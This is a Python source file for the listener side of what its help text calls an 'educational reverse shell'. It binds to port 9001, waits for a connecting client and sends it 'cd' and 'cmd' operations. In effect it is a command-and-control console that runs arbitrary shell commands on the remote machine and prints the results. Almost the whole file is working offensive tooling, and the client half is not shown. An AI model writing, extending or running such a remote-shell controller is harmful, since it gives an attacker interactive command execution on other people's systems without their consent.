import argparse
import socket
import json
import platform
import sys

__version__ = "1.0.0"

HOST = "0.0.0.0"
PORT = 9001
CLIENT_TIMEOUT = 60.0   
MAX_LINE = 1024 * 1024  
MIN_PYTHON = (3, 14)


def check_environment():
    """Verify the runtime environment; exit with a clear message and non-zero
    exit code instead of crashing later."""
    if sys.version_info < MIN_PYTHON:
        sys.exit(
            f"[ERROR] Kraver Python {MIN_PYTHON[0]}.{MIN_PYTHON[1]}+, "
            f"kor {platform.python_version()}."
        )


def build_request():
    """Prompt for an operation; return None to exit, False for 'skip'."""
    message = input("Server > ").strip()

    if message == "exit":
        return None
    if message == "cd":
        return {"operation": "cd", "arguments": [input("Enter directory: ")]}
    if message == "cmd":
        return {"operation": "cmd", "arguments": [input("Enter command: ")]}

    print(f"Unknown operation: {message!r}")
    return False


def handle_client(conn, address):
    print(f"Connected to {address}")
    conn.settimeout(CLIENT_TIMEOUT)

    with conn, conn.makefile("rb") as reader:
        while True:
            try:
                request = build_request()
            except (EOFError, KeyboardInterrupt):
                print("\nShutting down.")
                return

            if request is None:
                return
            if request is False:
                continue

            try:
                conn.sendall((json.dumps(request) + "\n").encode("utf-8"))
            except OSError as e:
                print(f"Failed to send request: {e}")
                return

            try:
                data = reader.readline(MAX_LINE + 1)
            except socket.timeout:
                print("Client timed out waiting for response.")
                return
            except OSError as e:
                print(f"Read error: {e}")
                return

            if not data:
                print("Client disconnected.")
                return

            if len(data) > MAX_LINE:
                print("Response too large; dropping connection.")
                return

            try:
                response = json.loads(data.decode("utf-8"))
            except (ValueError, UnicodeError) as e:
                print(f"Bad response from client: {e}")
                continue

            status = response.get("status", "?")
            result = response.get("result", "")
            print(f"[{status}] {result}")


def start_server():
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind((HOST, PORT))
            s.listen(1)
            print(f"Listening on {HOST}:{PORT}")

            while True:
                try:
                    conn, address = s.accept()
                except KeyboardInterrupt:
                    print("\nServer stopped.")
                    return 0
                handle_client(conn, address)
                print("Ready for next client...")
        return 0

    except KeyboardInterrupt:
        print("\nServer stopped.")
        return 0
    except OSError as e:
        print(f"Error: {e}", file=sys.stderr)
        return 1


def build_parser():
    parser = argparse.ArgumentParser(
        prog="bind-server",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=(
            """Educational reverse shell for programming
            Run command and then argument for command.
            Commands:
            cd : Changes working directory.
            cmd : Sends shell code to the client server
            exit : Exits environment
            """
        ),
    )
    parser.add_argument(
        "--version", "-v",
        action="version",
        version=f"%(prog)s {__version__}",
    )
    return parser


def main(argv=None):
    build_parser().parse_args(argv)
    check_environment()
    return start_server() or 0


if __name__ == "__main__":
    sys.exit(main())